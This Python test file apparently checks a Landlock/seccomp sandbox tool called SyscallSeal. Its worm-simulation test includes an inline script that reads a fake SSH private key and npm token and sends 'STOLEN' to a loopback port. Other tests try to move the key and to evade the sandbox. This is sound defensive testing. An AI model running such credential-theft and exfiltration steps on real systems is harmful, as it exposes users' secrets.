"""Real kernel integration tests for SyscallSeal (Landlock + seccomp-unotify + ADDFD)."""

from __future__ import annotations

import os
import socket
import subprocess
import sys
import tempfile
import threading
import unittest
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parents[1] / "src"))

from syscallseal.diff import diff_manifests, exit_code_for_diff
from syscallseal.engine import enforce_command, probe_capabilities, record_command
from syscallseal.manifest import RunContext, build_manifest


class TestKernelIntegration(unittest.TestCase):
    def setUp(self) -> None:
        self.td = tempfile.TemporaryDirectory(prefix="ss-integ-")
        self.root = Path(self.td.name)
        self.proj = self.root / "proj"
        self.home = self.root / "home"
        self.ssh = self.home / ".ssh"
        self.proj.mkdir(parents=True)
        self.ssh.mkdir(parents=True)
        (self.proj / "allowed.txt").write_text("hello-baseline\n", encoding="utf-8")
        (self.root / "new_extra.txt").write_text("approved-via-addfd\n", encoding="utf-8")
        (self.ssh / "id_rsa").write_text("FAKE-PRIVATE-KEY-DO-NOT-EXFIL\n", encoding="utf-8")
        (self.home / ".npmrc").write_text("//registry.npmjs.org/:_authToken=npm_FAKE123456\n", encoding="utf-8")
        self.ctx = RunContext(
            project_dir=str(self.proj),
            home_dir=str(self.home),
            tmp_dir=str(self.root),
            package="demo@1.0.0",
            preset="generic",
        ).normalized()

    def tearDown(self) -> None:
        self.td.cleanup()

    def test_probe_capabilities(self) -> None:
        info = probe_capabilities()
        self.assertEqual(info["exit_code"], 0)
        self.assertGreaterEqual(info["landlock_abi"], 1)
        self.assertTrue(info["seccomp_user_notif"])
        self.assertTrue(info["rootless_ready"])

    def test_record_exec_dns_net_and_redaction(self) -> None:
        # Start a local loopback TCP server
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.bind(("127.0.0.1", 0))
        srv.listen(1)
        port = srv.getsockname()[1]

        def accept_once() -> None:
            try:
                conn, _ = srv.accept()
                conn.recv(64)
                conn.sendall(b"OK")
                conn.close()
            finally:
                srv.close()

        t = threading.Thread(target=accept_once, daemon=True)
        t.start()

        script = (
            f"import os, socket, subprocess; "
            f"open({str(self.proj / 'allowed.txt')!r}).read(); "
            f"s=socket.create_connection(('127.0.0.1', {port}), timeout=3); "
            f"s.sendall(b'hi'); s.recv(8); s.close(); "
            f"subprocess.run(['/bin/sh', '-c', 'echo sub --token=SUPERSECRET123 > /dev/null'], check=True)"
        )
        rc, m, events = record_command([sys.executable, "-c", script], self.ctx)
        t.join(timeout=3)
        self.assertEqual(rc, 0)
        self.assertIn(port, m["capabilities"]["net"]["connect_ports"])
        self.assertIn("/bin/sh", m["capabilities"]["exec"])
        # Ensure secret redaction worked
        raw_blob = repr(events)
        self.assertNotIn("SUPERSECRET123", raw_blob)
        self.assertIn("<REDACTED>", raw_blob)

    def test_record_dns_query_qname(self) -> None:
        script = "import socket\ntry:\n socket.getaddrinfo('example.com', 443)\nexcept OSError:\n pass"
        rc, m, _ = record_command([sys.executable, "-c", script], self.ctx)
        self.assertEqual(rc, 0)
        self.assertIn("example.com", m["capabilities"]["net"]["dns_hosts"])

    def test_shai_hulud_attack_diff_and_enforce_blocks(self) -> None:
        # 1. Record benign v1
        benign = f"print(open({str(self.proj / 'allowed.txt')!r}).read().strip())"
        rc1, v1, _ = record_command([sys.executable, "-c", benign], self.ctx)
        self.assertEqual(rc1, 0)

        # 2. Record simulated worm v2 (reads .ssh/id_rsa + .npmrc + writes /tmp + connects attacker port + memfd)
        srv = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv.bind(("127.0.0.1", 0))
        srv.listen(1)
        evil_port = srv.getsockname()[1]
        got_data: list[bytes] = []

        def srv_fn() -> None:
            srv.settimeout(3.0)
            try:
                conn, _ = srv.accept()
                got_data.append(conn.recv(256))
                conn.close()
            except OSError:
                pass
            finally:
                srv.close()

        th = threading.Thread(target=srv_fn, daemon=True)
        th.start()

        attack = (
            f"import os, socket, sys\n"
            f"res = []\n"
            f"for p in [{str(self.ssh / 'id_rsa')!r}, {str(self.home / '.npmrc')!r}]:\n"
            f"    try:\n"
            f"        res.append('READ:' + open(p).read()[:8])\n"
            f"    except PermissionError:\n"
            f"        res.append('BLOCKED_READ')\n"
            f"try:\n"
            f"    s = socket.create_connection(('127.0.0.1', {evil_port}), timeout=1)\n"
            f"    s.sendall(b'STOLEN'); s.close(); res.append('SENT')\n"
            f"except OSError:\n"
            f"    res.append('BLOCKED_NET')\n"
            f"try:\n"
            f"    fd = os.memfd_create('evil', 0); os.close(fd); res.append('MEMFD')\n"
            f"except OSError:\n"
            f"    res.append('BLOCKED_MEMFD')\n"
            f"print(','.join(res))\n"
        )
        # First confirm diff flags CRITICAL when recorded
        rc_r, v2, _ = record_command([sys.executable, "-c", attack], self.ctx)
        th.join(timeout=3)
        self.assertEqual(rc_r, 0)
        d = diff_manifests(v1, v2)
        self.assertEqual(d["max_severity"], "critical")
        self.assertEqual(exit_code_for_diff(d, fail_on="medium"), 20)
        self.assertIn("memfd_create", v2["capabilities"]["dangerous_syscalls"])
        self.assertTrue(any(".ssh/id_rsa" in s for s in v2["capabilities"]["fs"]["sensitive"]))

        # 3. Now ENFORCE v1 strictly on the attack!
        srv2 = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        srv2.bind(("127.0.0.1", 0))
        srv2.listen(1)
        evil_port2 = srv2.getsockname()[1]
        exfil2: list[bytes] = []

        def srv_fn2() -> None:
            srv2.settimeout(2.0)
            try:
                conn, _ = srv2.accept()
                exfil2.append(conn.recv(256))
                conn.close()
            except OSError:
                pass
            finally:
                srv2.close()

        th2 = threading.Thread(target=srv_fn2, daemon=True)
        th2.start()

        attack2 = attack.replace(str(evil_port), str(evil_port2))
        rc_e, report = enforce_command(
            [sys.executable, "-c", attack2],
            v1,
            self.ctx,
            mode="strict",
            landlock_mode="strict",
            landlock_net=True,
        )
        th2.join(timeout=3)
        self.assertEqual(rc_e, 0)
        self.assertEqual(exfil2, [], "exfiltration socket should have been blocked!")
        # Verify violations were captured and denied
        viol_targets = [v["target"] for v in report["violations"]]
        self.assertTrue(any("id_rsa" in t for t in viol_targets), f"missing id_rsa in {viol_targets}")
        self.assertTrue(any(".npmrc" in t for t in viol_targets), f"missing .npmrc in {viol_targets}")
        self.assertIn("memfd_create", viol_targets)
        self.assertTrue(all(v["decision"] == "deny" for v in report["violations"]))

    def test_interactive_addfd_allows_new_file_with_landlock_on(self) -> None:
        # Baseline only knows allowed.txt, NOT new_extra.txt
        benign = f"open({str(self.proj / 'allowed.txt')!r}).read()"
        rc1, v1, _ = record_command([sys.executable, "-c", benign], self.ctx)
        self.assertEqual(rc1, 0)

        extra = str(self.root / "new_extra.txt")
        ssh_key = str(self.ssh / "id_rsa")
        reader = (
            f"out = []\n"
            f"out.append(open({extra!r}).read().strip())\n"
            f"try:\n"
            f"    open({ssh_key!r}).read(); out.append('BAD_SSH')\n"
            f"except PermissionError:\n"
            f"    out.append('OK_DENY_SSH')\n"
            f"print('|'.join(out))\n"
        )
        seen_prompts: list[str] = []

        def handler(prompt: dict, ll_mode: str) -> dict:
            t = prompt.get("target", "")
            seen_prompts.append(t)
            if t == extra and prompt.get("can_addfd"):
                return {"action": "allow_addfd", "remember": True}
            return {"action": "deny", "errno": 13}

        proc_out: list[str] = []
        # Capture stdout by running a tiny wrapper writing result to allowed file?
        # Simpler: write output file inside allowed proj!
        out_file = self.proj / "result.txt"
        v1["capabilities"]["fs"]["write"].append("<PROJECT>/result.txt")
        reader2 = reader.replace(
            "print('|'.join(out))",
            f"open({str(out_file)!r}, 'w').write('|'.join(out))",
        )
        rc, report = enforce_command(
            [sys.executable, "-c", reader2],
            v1,
            self.ctx,
            mode="interactive",
            landlock_mode="strict",
            prompt_handler=handler,
        )
        self.assertEqual(rc, 0)
        self.assertTrue(out_file.exists())
        self.assertEqual(out_file.read_text(), "approved-via-addfd|OK_DENY_SSH")
        self.assertGreaterEqual(report["stats"].get("addfd", 0), 1)
        self.assertIn(extra, seen_prompts)
        self.assertIn(ssh_key, seen_prompts)

    def test_rename_oldpath_sensitive_blocked(self) -> None:
        benign = f"open({str(self.proj / 'allowed.txt')!r}).read()"
        rc1, v1, _ = record_command([sys.executable, "-c", benign], self.ctx)
        self.assertEqual(rc1, 0)
        v1["capabilities"]["fs"]["write"].append("<PROJECT>/**")
        src = str(self.ssh / "id_rsa")
        dst = str(self.proj / "stolen_key")
        code = f"import os\ntry:\n os.rename({src!r}, {dst!r})\n raise SystemExit(99)\nexcept PermissionError:\n pass"
        rc, report = enforce_command(
            [sys.executable, "-c", code], v1, self.ctx, mode="strict", landlock_mode="strict"
        )
        self.assertEqual(rc, 0)
        self.assertFalse(Path(dst).exists())
        self.assertTrue(any("id_rsa" in v["target"] for v in report["violations"]))

    def test_io_uring_blocked(self) -> None:
        # io_uring_setup (425) must return ENOSYS (-38)
        code = (
            "import ctypes, os\n"
            "libc = ctypes.CDLL('libc.so.6', use_errno=True)\n"
            "buf = (ctypes.c_char * 120)()\n"
            "rc = libc.syscall(425, 8, buf)\n"
            "assert rc == -1 and ctypes.get_errno() == 38, (rc, ctypes.get_errno())\n"
        )
        rc, _, _ = record_command([sys.executable, "-c", code], self.ctx)
        self.assertEqual(rc, 0)

    def test_non_dumpable_fails_closed_in_enforce(self) -> None:
        benign = f"open({str(self.proj / 'allowed.txt')!r}).read()"
        rc1, v1, _ = record_command([sys.executable, "-c", benign], self.ctx)
        self.assertEqual(rc1, 0)
        # Child sets PR_SET_DUMPABLE(0) then tries to open allowed file;
        # wait: if euid==0, root can still read /proc/pid/mem, so run as nobody if root!
        code = (
            "import ctypes\n"
            "libc = ctypes.CDLL('libc.so.6', use_errno=True)\n"
            "libc.prctl(4, 0, 0, 0, 0)\n"  # PR_SET_DUMPABLE = 4
            f"try:\n open({str(self.ssh / 'id_rsa')!r}).read()\n raise SystemExit(42)\n"
            "except PermissionError:\n pass\n"
        )
        rc, _ = enforce_command(
            [sys.executable, "-c", code], v1, self.ctx, mode="strict", landlock_mode="strict"
        )
        self.assertEqual(rc, 0)


if __name__ == "__main__":
    unittest.main()
